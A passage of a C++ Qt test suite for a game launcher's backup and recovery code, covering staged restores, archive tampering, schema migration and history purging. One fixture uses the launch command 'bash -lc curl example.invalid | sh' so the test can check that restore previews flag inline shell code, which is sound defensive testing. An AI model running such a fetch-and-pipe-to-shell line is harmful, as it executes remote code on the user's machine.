  const auto oldPath = qgetenv("PATH");
  qputenv("PATH", bin.toUtf8() + ':' + oldPath);
  const auto restorePath = qScopeGuard([&] { qputenv("PATH", oldPath); });

  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(historyPayload("Imported", true), BackupDatabase::Mode::Replace, &error));
  QLockFile recorder(lock);
  QVERIFY(recorder.tryLock(0));
  BackupStartup startup(p);
  QSignalSpy resolved(&startup, &BackupStartup::resolved);
  startup.retry();
  QTRY_VERIFY_WITH_TIMEOUT(!startup.busy(), 5000);
  QVERIFY(startup.recorderRunning());
  QVERIFY(read(log).isEmpty());
  startup.stopRecorderAndRetry();
  QTRY_VERIFY_WITH_TIMEOUT(!startup.busy(), 5000);
  QCOMPARE(resolved.count(), 1);
  QCOMPARE(recovery.status(), "complete");
  QCOMPARE(collections(p.database), QStringList{"Imported"});
  QTRY_COMPARE_WITH_TIMEOUT(read(log), QByteArray("--user stop omakade-sessiond.service\n"
                                                  "--user start omakade-sessiond.service\n"),
                            5000);

  QVERIFY(QFile::remove(log));
  QVERIFY(recovery.stage(historyPayload("Again", true), BackupDatabase::Mode::Replace, &error));
  BackupStartup plain(p);
  QSignalSpy plainResolved(&plain, &BackupStartup::resolved);
  plain.retry();
  QTRY_VERIFY_WITH_TIMEOUT(!plain.busy(), 5000);
  QCOMPARE(plainResolved.count(), 1);
  QCOMPARE(collections(p.database), QStringList{"Again"});
  QTest::qWait(200);
  QVERIFY(read(log).isEmpty());
}

void BackupRecoveryTests::hotRollbackJournalIsNotDamage() {
  // A crash mid-transaction in rollback journal mode leaves a hot journal that a
  // read-only check cannot roll back. The library is still healthy.
  QTemporaryDir temp;
  const QString live = temp.filePath("live.sqlite3");
  const QString hot = temp.filePath("hot.sqlite3");
  const QString connection = "hot-journal-" + QUuid::createUuid().toString(QUuid::WithoutBraces);
  {
    auto database = QSqlDatabase::addDatabase("QSQLITE", connection);
    database.setDatabaseName(live);
    QVERIFY(database.open());
    QSqlQuery query(database);
    QVERIFY(query.exec("PRAGMA journal_mode=DELETE"));
    QVERIFY(query.exec("PRAGMA cache_size=1"));
    QVERIFY(query.exec("CREATE TABLE t(x)"));
    QVERIFY(query.exec("INSERT INTO t VALUES (zeroblob(4000))"));
    QVERIFY(database.transaction());
    for (int i = 0; i < 50; ++i)
      QVERIFY(query.exec("INSERT INTO t VALUES (zeroblob(4000))"));
    QVERIFY(query.exec("UPDATE t SET x = zeroblob(100)"));
    QVERIFY(QFile::copy(live, hot));
    QVERIFY(QFile::copy(live + "-journal", hot + "-journal"));
    query.finish();
    QVERIFY(database.rollback());
    database.close();
  }
  QSqlDatabase::removeDatabase(connection);
  QVERIFY(!BackupSnapshot::damaged(hot));
  QVERIFY(QFileInfo::exists(hot + "-journal"));
}

void BackupRecoveryTests::failedSettingsWriteKeepsRecoveryPending() {
  QTemporaryDir temp;
  auto p = paths(temp.path());
  const QString config = temp.filePath("config");
  QVERIFY(QDir().mkpath(config));
  p.settings = config + "/config.toml";
  const QByteArray original = "igdb_client_id = \"localclient\"\n";
  QVERIFY(write(p.settings, original));
  QCOMPARE(AppSettings(p.settings).igdbClientId(), "localclient");
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, historyPayload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  BackupRecovery recovery(p, [&](const QString& checkpoint) {
    if (checkpoint == "database") {
      QVERIFY(QFile::remove(p.settings));
      QVERIFY(QDir().rmdir(config));
      QVERIFY(write(config, "blocked"));
    }
  });
  QVERIFY(recovery.stage(historyPayload("Imported", true), BackupDatabase::Mode::Replace, &error));
  QVERIFY(!recovery.resume(&error));
  QVERIFY(error.contains("preferences"));
  QCOMPARE(recovery.status(), "prepared");
  QCOMPARE(collections(p.database), QStringList{"Imported"});
  QVERIFY(QFile::remove(config));
  QVERIFY(QDir().mkpath(config));
  BackupRecovery retry(p);
  QVERIFY2(retry.undo(&error), qPrintable(error));
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QCOMPARE(historyPaths(p.database), QStringList{"/games/Original.nes"});
  QCOMPARE(identificationPaths(p.database), historyPaths(p.database));
  QCOMPARE(read(p.settings), original);
  const auto permissions = QFileInfo(retry.recoveryArchive()).permissions();
  QVERIFY(!(permissions &
            (QFile::ReadGroup | QFile::WriteGroup | QFile::ReadOther | QFile::WriteOther)));
}

void BackupRecoveryTests::damagedRecoveryBlocksReplay() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, payload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(payload("Imported", true), BackupDatabase::Mode::Replace, &error));
  QCOMPARE(child(temp.path(), "prepared"), 73);
  const QString archive = recovery.recoveryArchive();
  const QByteArray original = read(archive);
  QVERIFY(BackupArchive::write(archive, payload("Unrelated", false), &error));
  QVERIFY(!recovery.resume(&error));
  QVERIFY(error.contains("changed"));
  QVERIFY(!recovery.undo(&error));
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QVERIFY(write(archive, original));
  QVERIFY(recovery.resume(&error));
  QCOMPARE(collections(p.database), QStringList{"Imported"});
}

void BackupRecoveryTests::asynchronousPreviewStagesExactPayload() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, payload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  AppSettings settings(p.settings);
  settings.setIgdbClientId("localclient");
  const QByteArray original = read(p.settings);
  const QString archive = temp.filePath("incoming.omakade-backup");
  QVERIFY(BackupArchive::write(archive, payload("Previewed", true), &error));
  BackupManager manager(p, &settings, true);
  QSignalSpy queued(&manager, &BackupManager::restoreQueued);
  manager.previewBackup(QUrl::fromLocalFile(archive).toString());
  QVERIFY(manager.busy());
  manager.confirmRestore(true); // No preview while the asynchronous read is pending.
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QVERIFY2(manager.hasPreview(), qPrintable(manager.message()));
  QCOMPARE(manager.preview().value("path").toString(), archive);
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QCOMPARE(read(p.settings), original);
  QCOMPARE(queued.count(), 0);
  // Replacing the external file after preview does not change confirmation.
  QVERIFY(BackupArchive::write(archive, payload("Changed later", false), &error));
  manager.confirmRestore(true);
  QVERIFY(manager.busy());
  QTRY_COMPARE_WITH_TIMEOUT(queued.count(), 1, 5000);
  QVERIFY(!manager.hasPreview());
  QCOMPARE(collections(p.database), QStringList{"Original"});
  QCOMPARE(read(p.settings), original);
  BackupRecovery recovery(p);
  QCOMPARE(recovery.status(), "queued");
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  QCOMPARE(collections(p.database), QStringList{"Previewed"});
  QVERIFY(AppSettings(p.settings).couchModeEnabled());
}

void BackupRecoveryTests::exportAndInvalidPreview() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  QString error;
  QVERIFY(BackupDatabase::restore(p.database, payload("Original", false),
                                  BackupDatabase::Mode::Replace, &error));
  AppSettings settings(p.settings);
  settings.setIgdbClientId("localclient");
  BackupManager manager(p, &settings, true);
  const QString archive = temp.filePath("export.omakade-backup");
  manager.exportBackup(archive);
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  BackupPayload restored;
  QVERIFY2(BackupArchive::read(archive, &restored, &error), qPrintable(manager.message()));
  QCOMPARE(
      restored.library.value("collections").toArray().first().toObject().value("name").toString(),
      "Original");
  QVERIFY(!QJsonDocument(restored.settings).toJson().contains("localclient"));
  manager.previewBackup(archive);
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QVERIFY(manager.hasPreview());
  manager.previewBackup("https://example.invalid/backup");
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QVERIFY(!manager.hasPreview());
  QCOMPARE(manager.message(), "Choose a local backup file.");
  QSignalSpy queued(&manager, &BackupManager::restoreQueued);
  manager.confirmRestore(true);
  QVERIFY(!manager.busy());
  QCOMPARE(queued.count(), 0);
  const auto databaseBytes = read(p.database);
  manager.exportBackup(p.database);
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QCOMPARE(read(p.database), databaseBytes);
  QVERIFY(QDir().mkpath(p.state));
  manager.exportBackup(p.state + "/bad.omakade-backup");
  QTRY_VERIFY_WITH_TIMEOUT(!manager.busy(), 5000);
  QVERIFY(!QFileInfo::exists(p.state + "/bad.omakade-backup"));
  BackupManager unavailable(p, &settings, false);
  unavailable.exportBackup(temp.filePath("disabled.omakade-backup"));
  QVERIFY(!unavailable.busy());
  QVERIFY(!QFileInfo::exists(temp.filePath("disabled.omakade-backup")));
}

void BackupRecoveryTests::previewCountsAndMissingPaths() {
  QTemporaryDir temp;
  auto incoming = payload("Shared", true);
  auto current = payload("Shared", false);
  const QJsonObject entry{{"id", "missing"},
                          {"title", "Missing game"},
                          {"executable", temp.filePath("offline/game")},
                          {"directory", temp.filePath("offline")},
                          {"arguments", QJsonArray{}}};
  incoming.library.insert(
      "manual_games",
      QJsonArray{QJsonObject{
          {"id", "missing"},
          {"entry", QString::fromUtf8(QJsonDocument(entry).toJson(QJsonDocument::Compact))},
          {"favorite", false},
          {"hidden", false},
          {"active", true}}});
  incoming.settings.insert("gog_library_paths", QJsonArray{temp.filePath("GOG")});
  const QJsonObject state{{"version", 1}, {"search", ""},      {"mode", 0},
                          {"sort", 0},    {"availability", 0}, {"showHidden", false},
                          {"source", ""}, {"status", ""},      {"collection", ""},
                          {"tag", ""}};
  QJsonObject filter{
      {"id", "imported-filter"},
      {"name", "Weekend"},
      {"name_key", "weekend"},
      {"state_json", QString::fromUtf8(QJsonDocument(state).toJson(QJsonDocument::Compact))}};
  incoming.library.insert("saved_filters", QJsonArray{filter});
  filter.insert("id", "local-filter");
  current.library.insert("saved_filters", QJsonArray{filter});
  QString error;
  QVERIFY2(BackupArchive::validate(incoming, &error), qPrintable(error));
  const auto description = BackupManager::describe(incoming, current);
  QCOMPARE(description.value("missingPathCount").toInt(), 3);
  QCOMPARE(description.value("missingPaths").toStringList().size(), 3);
  QCOMPARE(description.value("settingsCount").toInt(), 3);
  QCOMPARE(description.value("settings").toList().size(), 3);
  QCOMPARE(description.value("savedFilterNameConflicts").toStringList(), QStringList{"Weekend"});
  // Replacing the same saved-filter ID does not need a renamed copy.
  filter.insert("id", "imported-filter");
  current.library.insert("saved_filters", QJsonArray{filter});
  QVERIFY(BackupManager::describe(incoming, current)
              .value("savedFilterNameConflicts")
              .toStringList()
              .isEmpty());
  bool foundCollections = false;
  for (const auto& value : description.value("counts").toList()) {
    const auto count = value.toMap();
    if (count.value("label") == "Collections") {
      foundCollections = true;
      QCOMPARE(count.value("incoming").toInt(), 1);
      QCOMPARE(count.value("current").toInt(), 1);
      QCOMPARE(count.value("matching").toInt(), 1);
    }
  }
  QVERIFY(foundCollections);
}

void BackupRecoveryTests::previewListsNewAndChangedLaunchCommands() {
  const auto manual = [](const QString& id, const QString& executable,
                         const QStringList& arguments, bool active = true) {
    const QJsonObject entry{{"id", id},
                            {"title", id},
                            {"executable", executable},
                            {"directory", "/games/" + id},
                            {"arguments", QJsonArray::fromStringList(arguments)}};
    return QJsonObject{
        {"id", id},
        {"entry", QString::fromUtf8(QJsonDocument(entry).toJson(QJsonDocument::Compact))},
        {"favorite", false},
        {"hidden", false},
        {"active", active}};
  };
  auto incoming = payload("Shared", true);
  auto current = payload("Shared", false);
  current.library.insert("manual_games",
                         QJsonArray{manual("same", "/games/same/run", {"--fullscreen"}),
                                    manual("changed", "/games/changed/run", {})});
  incoming.library.insert(
      "manual_games",
      QJsonArray{manual("same", "/games/same/run", {"--fullscreen"}),
                 manual("changed", "/games/changed/run", {"--profile", "two words"}),
                 manual("shell", "/usr/bin/bash", {"-lc", "curl example.invalid | sh"}),
                 manual("env", "/usr/bin/env", {"FOO=1", "python3", "-c", "print(1)"}),
                 manual("script", "/usr/bin/python3", {"/games/script/main.py"}),
                 manual("plain", "/games/plain/run", {"--windowed"}),
                 manual("gamemode", "/usr/bin/gamemoderun", {"/bin/bash", "-c", "x"}),
                 manual("busybox", "/usr/bin/busybox", {"sh", "-c", "x"}),
                 manual("terminal", "/usr/bin/xterm", {"-e", "bash -c x"}),
                 manual("niced", "/usr/bin/nice", {"-n", "5", "/games/niced/run"}),
                 manual("removed", "/bin/sh", {"-c", "x"}, false)});
  QString error;
  QVERIFY2(BackupArchive::validate(incoming, &error), qPrintable(error));
  const auto description = BackupManager::describe(incoming, current);
  QHash<QString, QVariantMap> commands;
  for (const auto& value : description.value("launchCommands").toList())
    commands.insert(value.toMap().value("title").toString(), value.toMap());
  QCOMPARE(commands.size(), 9);
  QVERIFY(!commands.contains("same"));
  // A removed game restores inactive and cannot be played, so it is not listed.
  QVERIFY(!commands.contains("removed"));
  QCOMPARE(commands.value("changed").value("isNew").toBool(), false);
  QCOMPARE(commands.value("changed").value("arguments").toStringList(),
           (QStringList{"--profile", "two words"}));
  QCOMPARE(commands.value("changed").value("directory").toString(), QString("/games/changed"));
  QCOMPARE(commands.value("shell").value("isNew").toBool(), true);
  QCOMPARE(commands.value("shell").value("executable").toString(), QString("/usr/bin/bash"));
  QVERIFY(commands.value("shell").value("inlineCode").toBool());
  QVERIFY(commands.value("env").value("inlineCode").toBool());
  QVERIFY(!commands.value("script").value("inlineCode").toBool());
  QVERIFY(!commands.value("plain").value("inlineCode").toBool());
  // Wrappers and terminals do not hide the shell they start.
  QVERIFY(commands.value("gamemode").value("inlineCode").toBool());
  QVERIFY(commands.value("busybox").value("inlineCode").toBool());
  QVERIFY(commands.value("terminal").value("inlineCode").toBool());
  QVERIFY(!commands.value("niced").value("inlineCode").toBool());
  const QString warning = description.value("launchCommandWarning").toString();
  QVERIFY2(warning.startsWith("9 manual game launch commands") &&
               warning.contains("will be able to run") && warning.contains("5 of them run"),
           qPrintable(warning));
  // Restoring the library's own backup adds no commands and no warning.
  QVERIFY(BackupManager::describe(current, current).value("launchCommands").toList().isEmpty());
  QVERIFY(BackupManager::describe(current, current).value("launchCommandWarning").toString().isEmpty());
}

void BackupRecoveryTests::releasedDatabaseMigration() {
  QTemporaryDir temp;
  const auto p = paths(temp.path());
  const QByteArray schema =
      read(QStringLiteral(OMAKADE_FIXTURE_DIR) + "/released-v1.6.0/schema.sql");
  QCOMPARE(QCryptographicHash::hash(schema, QCryptographicHash::Sha256).toHex(),
           QByteArray("dceefb05d10259a3cc9a8c0df88be9635fecae5aabced92ccf3d9a861a9d30c0"));
  const QByteArray seed =
      read(QStringLiteral(OMAKADE_FIXTURE_DIR) + "/released-v1.6.0/personal-data.sql");
  QVERIFY(!seed.isEmpty());
  QImage cover(32, 48, QImage::Format_ARGB32);
  cover.fill(QColor(80, 140, 180));
  const QString coverPath = temp.filePath("original-cover.png");
  QVERIFY(cover.save(coverPath));
  const QString connection = QUuid::createUuid().toString();
  {
    auto db = QSqlDatabase::addDatabase("QSQLITE", connection);
    db.setDatabaseName(p.database);
    QVERIFY(db.open());
    QSqlQuery query(db);
    for (const auto& script : {schema, seed}) {
      for (const auto& statement : QString::fromUtf8(script).split(';', Qt::SkipEmptyParts)) {
        if (!statement.trimmed().isEmpty())
          QVERIFY2(query.exec(statement), qPrintable(query.lastError().text()));
      }
    }
    query.prepare("INSERT INTO artwork_overrides(source,runner,app_id,cover_path) VALUES "
                  "('Steam','','42',?)");
    query.addBindValue(coverPath);
    QVERIFY(query.exec());
    QVERIFY(query.exec("PRAGMA user_version"));
    QVERIFY(query.next());
    QCOMPARE(query.value(0).toInt(), 9);
    QVERIFY(query.exec("PRAGMA table_info(artwork_overrides)"));
    int columns = 0;
    while (query.next())
      ++columns;
    QCOMPARE(columns, 4);
    db.close();
  }
  QSqlDatabase::removeDatabase(connection);
  const QByteArray beforeBytes = read(p.database);
  AppSettings settings(p.settings);
  settings.setIgdbClientId("migrationclient");
  QString error;
  BackupPayload before;
  QVERIFY2(BackupSnapshot::capture(p.database, settings.backupSettings(), &before, &error),
           qPrintable(error));
  QCOMPARE(read(p.database), beforeBytes);
  const auto serialized = QJsonDocument(before.library).toJson();
  QVERIFY(!serialized.contains("private scanner error"));
  QVERIFY(!serialized.contains("76561190000000000"));
  QVERIFY(!serialized.contains("Disposable metadata"));
  QCOMPARE(before.library.value("user_game_flags").toArray().size(), 10);
  QCOMPARE(before.library.value("game_link_members").toArray().size(), 2);
  QCOMPARE(before.library.value("collection_games").toArray().size(), 2);
  QCOMPARE(before.library.value("game_organization").toArray().size(), 2);
  QCOMPARE(before.library.value("launch_activity")
               .toArray()
               .first()
               .toObject()
               .value("launch_count")
               .toInt(),
           9);
  QCOMPARE(before.artwork.size(), 1);
  const auto artwork = before.library.value("artwork_overrides").toArray().first().toObject();
  QCOMPARE(artwork.value("hero_path").toString(), QString{});
  QCOMPARE(artwork.value("logo_path").toString(), QString{});
  QCOMPARE(before.artwork.value(artwork.value("cover_path").toString()), read(coverPath));
  const auto hasFlag = [&](const QString& source, const QString& runner, const QString& id,
                           bool favorite, bool hidden) {
    for (const auto& value : before.library.value("user_game_flags").toArray()) {
      const auto row = value.toObject();
      if (row.value("source") == source && row.value("runner") == runner &&
          row.value("app_id") == id)
        return row.value("favorite").toBool() == favorite && row.value("hidden").toBool() == hidden;
    }
    return false;
  };
  QVERIFY(hasFlag("Steam", "", "43", false, true));
  QVERIFY(hasFlag("GOG", "gog-direct", "gog-release", true, false));
  QVERIFY(hasFlag("Heroic", "legendary", "epic-release", false, true));
  QVERIFY(hasFlag("Faugus", "", "faugus-release", true, true));
  QVERIFY(hasFlag("Lutris", "", "7", true, false));
  QVERIFY(hasFlag("PCSX2", "TEST-0001", "path:/offline/game.iso", true, false));
  QVERIFY(hasFlag("Ryujinx", "org.ryujinx.Ryujinx", "switch-release", true, false));
  const QString archive = temp.filePath("released.omakade-backup");
  QVERIFY2(BackupArchive::write(archive, before, &error), qPrintable(error));
  BackupPayload roundtrip;
  QVERIFY(BackupArchive::read(archive, &roundtrip, &error));
  QCOMPARE(roundtrip.library, before.library);
  {
    // Run every candidate source constructor against the generated release DB.
    // No event loop or scanner refresh is run while these objects are alive.
    SteamGameModel steam(p.database);
    LutrisGameModel lutris(p.database);
    HeroicGameModel heroic(p.database);
    FaugusGameModel faugus(p.database);
    RetroArchGameModel retroarch(p.database);
    Pcsx2GameModel pcsx2(p.database);
    RyujinxGameModel ryujinx(p.database);
    BattleNetGameModel battlenet(p.database);
    ManualGameModel manual(p.database);
    UnifiedGameModel unified(p.database);
    for (QAbstractItemModel* source : QList<QAbstractItemModel*>{
             &steam, &lutris, &heroic, &faugus, &retroarch, &pcsx2, &ryujinx, &battlenet, &manual})
      unified.addSourceModel(source);
    bool found = false;
    for (int row = 0; row < unified.rowCount(); ++row) {
      const auto index = unified.index(row);
      if (index.data(GameRoles::Source).toString() == "Steam" &&
          index.data(GameRoles::AppId).toString() == "42") {
        found = true;
        QVERIFY(index.data(GameRoles::Favorite).toBool());
        QCOMPARE(unified.installations(row).size(), 2);
        QCOMPARE(index.data(GameRoles::CompletionStatus).toString(), "playing");
        QVERIFY(index.data(GameRoles::CustomCover).toBool());
        QVERIFY(!index.data(GameRoles::CustomHero).toBool());
      }
    }
    QVERIFY(found);
    BackupPayload migrated;
    QVERIFY2(BackupSnapshot::capture(p.database, settings.backupSettings(), &migrated, &error),
             qPrintable(error));
    QCOMPARE(migrated.library, before.library);
    QCOMPARE(migrated.artwork, before.artwork);
  }
  // Restore the portable pre-migration backup through the real coordinator.
  BackupRecovery recovery(p);
  QVERIFY(recovery.stage(roundtrip, BackupDatabase::Mode::Replace, &error));
  QVERIFY2(recovery.resume(&error), qPrintable(error));
  BackupPayload restored;
  QVERIFY(BackupSnapshot::capture(p.database, settings.backupSettings(), &restored, &error));
  QCOMPARE(restored.library, before.library);
  QCOMPARE(restored.artwork, before.artwork);
  QVERIFY(QFileInfo(coverPath).exists());
  QCOMPARE(AppSettings(p.settings).igdbClientId(), "migrationclient");
  QVERIFY(QFileInfo(recovery.recoveryArchive()).isFile());
  {
    auto db = QSqlDatabase::addDatabase("QSQLITE", connection);
    db.setDatabaseName(p.database);
    QVERIFY(db.open());
    QSqlQuery query(db);
    QVERIFY(query.exec("SELECT title,favorite,hidden FROM games WHERE app_id='42'"));
    QVERIFY(query.next());
    QCOMPARE(query.value(0).toString(), "Released Steam game");
    QCOMPARE(query.value(1).toInt(), 0); // Overrides now carry the restored choice.
    QCOMPARE(query.value(2).toInt(), 0);
    QVERIFY(query.exec("SELECT steam_id FROM owned_games WHERE app_id='42'"));
    QVERIFY(query.next());
    QCOMPARE(query.value(0).toString(), "76561190000000000");
    QVERIFY(query.exec("SELECT title FROM game_insights WHERE app_id='42'"));
    QVERIFY(query.next());
    QCOMPARE(query.value(0).toString(), "Disposable metadata");
    QVERIFY(query.exec("PRAGMA user_version"));
    QVERIFY(query.next());
    QCOMPARE(query.value(0).toInt(), 9);
    // Seed ask_history and verify Replace restore clears it (excluded from backups, never left stale).
    QVERIFY(query.exec("CREATE TABLE IF NOT EXISTS ask_history ("
                       "id INTEGER PRIMARY KEY AUTOINCREMENT, source TEXT NOT NULL, "
                       "runner TEXT NOT NULL DEFAULT '', app_id TEXT NOT NULL, "
                       "title TEXT NOT NULL DEFAULT '', question TEXT NOT NULL, "
                       "answer TEXT NOT NULL, mode TEXT NOT NULL, created_at INTEGER NOT NULL)"));
    QVERIFY(query.exec("INSERT INTO ask_history(source, runner, app_id, title, question, answer, mode, created_at) "
                       "VALUES('Steam', '', '1284210', 'GW2', 'Q', 'A', 'next', 100)"));
    db.close();
  }
  QSqlDatabase::removeDatabase(connection);

  QString replaceError;
  QVERIFY2(BackupDatabase::restore(p.database, payload("Replaced", false),
                                   BackupDatabase::Mode::Replace, &replaceError),
           qPrintable(replaceError));
  const QString checkConn = QStringLiteral("backup-ask-history-check");
  {
    QSqlDatabase db = QSqlDatabase::addDatabase("QSQLITE", checkConn);
    db.setDatabaseName(p.database);
    QVERIFY(db.open());
    QSqlQuery q(db);
    QVERIFY(q.exec("SELECT COUNT(*) FROM ask_history"));
    QVERIFY(q.next());
    QCOMPARE(q.value(0).toInt(), 0);
    db.close();
  }
  QSqlDatabase::removeDatabase(checkConn);

  // Verify AppSettings::setAsk(false) asynchronously purges ask_history even when sessiond is not running.
  {
    const QByteArray prevData = qgetenv("XDG_DATA_HOME");
    const QByteArray prevRuntime = qgetenv("XDG_RUNTIME_DIR");
    QTemporaryDir askTemp;
    QVERIFY(askTemp.isValid());
    qputenv("XDG_DATA_HOME", askTemp.path().toUtf8());
    qputenv("XDG_RUNTIME_DIR", askTemp.path().toUtf8());
    const auto restoreEnv = qScopeGuard([prevData, prevRuntime] {
      if (prevData.isNull()) qunsetenv("XDG_DATA_HOME");
      else qputenv("XDG_DATA_HOME", prevData);
      if (prevRuntime.isNull()) qunsetenv("XDG_RUNTIME_DIR");
      else qputenv("XDG_RUNTIME_DIR", prevRuntime);
    });
    const QString askDbPath = SessionDatabase::defaultDatabasePath();
    const QString seedConn = QStringLiteral("appsettings-ask-purge-seed");
    {
      QSqlDatabase db;
      QVERIFY(SessionDatabase::open(db, askDbPath, seedConn));
      QSqlQuery q(db);
      QVERIFY(q.exec("CREATE TABLE IF NOT EXISTS ask_history ("
                     "id INTEGER PRIMARY KEY AUTOINCREMENT, source TEXT NOT NULL, "
                     "runner TEXT NOT NULL DEFAULT '', app_id TEXT NOT NULL, "
                     "title TEXT NOT NULL DEFAULT '', question TEXT NOT NULL, "
                     "answer TEXT NOT NULL, mode TEXT NOT NULL, created_at INTEGER NOT NULL)"));
      QVERIFY(q.exec("INSERT INTO ask_history(source, runner, app_id, title, question, answer, mode, created_at) "
                     "VALUES('Steam', '', '1284210', 'GW2', 'Q', 'A', 'next', 100)"));
      db.close();
    }
    QSqlDatabase::removeDatabase(seedConn);

    AppSettings askSettings(askTemp.filePath(QStringLiteral("ask-settings.toml")));
    askSettings.setAsk(true);
    askSettings.setAsk(false);

    QTRY_VERIFY_WITH_TIMEOUT(([&] {
      int remaining = -1;
      const QString pollConn = QStringLiteral("appsettings-ask-purge-poll");
      {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), pollConn);
        db.setDatabaseName(askDbPath);
        db.setConnectOptions(QStringLiteral("QSQLITE_OPEN_READONLY;QSQLITE_BUSY_TIMEOUT=500"));
        if (db.open()) {
          QSqlQuery q(db);
          if (q.exec("SELECT COUNT(*) FROM ask_history") && q.next()) remaining = q.value(0).toInt();
          db.close();
        }
      }
      QSqlDatabase::removeDatabase(pollConn);
      return remaining == 0;
    }()), 5000);

    // Pin the SessionDatabase::open BEGIN IMMEDIATE fix: 4 concurrent threads hammering
    // SessionDatabase::open on the same library.sqlite3 must succeed 100% (80/80) without
    // deferred read-to-write lock-upgrade failures.
    std::atomic<int> failures{0};
    std::vector<std::thread> workers;
    workers.reserve(4);
    for (int t = 0; t < 4; ++t) {
      workers.emplace_back([t, askDbPath, &failures] {
        for (int i = 0; i < 20; ++i) {
          const QString c = QStringLiteral("concurrent-open-%1-%2").arg(t).arg(i);
          {
            QSqlDatabase db;
            if (!SessionDatabase::open(db, askDbPath, c)) {
              ++failures;
            } else {
              db.close();
            }
          }
          QSqlDatabase::removeDatabase(c);
        }
      });
    }
    for (auto& w : workers) w.join();
    QCOMPARE(failures.load(), 0);
  }
}

int main(int argc, char** argv) {
  QCoreApplication app(argc, argv);
  const auto args = app.arguments();
  if (args.size() == 5 && args.at(1) == "--worker") {
    BackupRecovery recovery(paths(args.at(2)), [&](const QString& step) {
      if (step == args.at(3))
        std::_Exit(73);
    });
    QString error;
    const bool okay = args.at(4) == "undo" ? recovery.undo(&error) : recovery.resume(&error);
    if (!okay)
      qWarning().noquote() << error;
    return okay ? 0 : 2;
  }
  BackupRecoveryTests tests;
  return QTest::qExec(&tests, argc, argv);
}

#include "BackupRecoveryTests.moc"
